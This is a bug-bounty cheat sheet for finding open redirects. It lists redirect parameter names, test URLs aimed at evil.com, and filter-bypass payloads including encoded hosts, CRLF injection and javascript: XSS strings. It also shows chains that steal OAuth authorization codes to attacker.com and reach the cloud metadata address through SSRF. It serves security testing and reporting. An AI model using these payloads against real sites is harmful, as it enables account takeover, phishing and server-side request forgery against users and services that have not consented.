# Hunt: Open Redirect

## Why It Matters

Open redirect alone is Low/Informational. Chain it to escalate:
- **Open Redirect → ATO**: Trick OAuth `redirect_uri` to attacker's URL → steal auth code
- **Open Redirect → SSRF**: Some backends follow redirects with server-side requests
- **Open Redirect → Phishing**: Redirect from trusted domain to attacker phishing page
- **Open Redirect → CORS bypass**: Chain with CORS misconfiguration

## Detection

### Common Parameters
```
?next=
?url=
?target=
?redir=
?redirect=
?redirect_uri=
?redirect_url=
?return=
?returnTo=
?return_url=
?returnUrl=
?continue=
?destination=
?dest=
?forward=
?to=
?out=
?view=
?from=
?goto=
?site=
?ref=
?reference=
?link=
?jump=
```

### Basic Test
```
https://target.com/login?next=https://evil.com
https://target.com/sso?redirect=https://evil.com
https://target.com/logout?returnUrl=//evil.com
```

## Bypass Techniques

### Protocol Variations
```
https://evil.com
//evil.com              (protocol-relative)
http://evil.com
javascript:alert(1)    (triggers XSS if unfiltered)
data:text/html,<script>alert(1)</script>
```

### Host Confusion
```
https://target.com.evil.com        (target as subdomain)
https://target-com.evil.com        (hyphen instead of dot)
https://evil.com?foo=target.com    (target as parameter)
https://evil.com#target.com        (target in fragment)
https://target.com@evil.com        (credentials trick)
```

### Path Tricks
```
https://evil.com/target.com        (target as path)
//evil.com/%2F..                   (encoded slash)
//evil.com/%252F..                 (double-encoded)
```

### Whitelist Bypass (if `target.com` is whitelisted)
```
https://evil.com.target.com        (subdomain of whitelisted)
https://target.com.evil.com        (target as subdomain of attacker)
https://target.com%40evil.com      (URL-encoded @)
```

### Encoded Values
```
%2F%2Fevil.com
%68%74%74%70%73%3a%2f%2f%65%76%69%6c%2e%63%6f%6d
\x2F\x2Fevil.com
```

### CRLF + Redirect
```
?url=https://evil.com%0d%0aLocation:%20https://evil.com
```

## Open Redirect → OAuth Code Theft

If the app has OAuth and allows `redirect_uri` to be an open redirect:

```
# Normal OAuth flow:
https://target.com/oauth?client_id=X&redirect_uri=https://target.com/callback&...

# Attack:
https://target.com/oauth?client_id=X&redirect_uri=https://target.com/redirect?next=https://attacker.com&...

# When victim clicks "Authorize":
1. Auth code sent to target.com/redirect?next=attacker.com&code=SECRETCODE
2. Target redirects to attacker.com?next=attacker.com&code=SECRETCODE
3. Attacker gets code in Referer header or access logs
```

## Open Redirect → SSRF

If backend follows the redirect:
```
# Backend fetching user-supplied URL
POST /preview
{"url": "https://target.com/redirect?to=http://169.254.169.254/"}

# If backend follows: target.com/redirect → 169.254.169.254
# SSRF via trusted redirect
```

## PoC for Report

```
Victim URL:
https://target.com/login?next=https://evil.com

After login, user is redirected to evil.com instead of the app.

Impact: Can be used for phishing, credential harvesting, or OAuth token theft.
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Open redirect alone | Low-Informational |
| Open redirect → OAuth code theft → ATO | Critical |
| Open redirect → SSRF | High-Critical |
| Open redirect → phishing with branded URL | Low-Medium |
| Open redirect in email notification link | Medium |
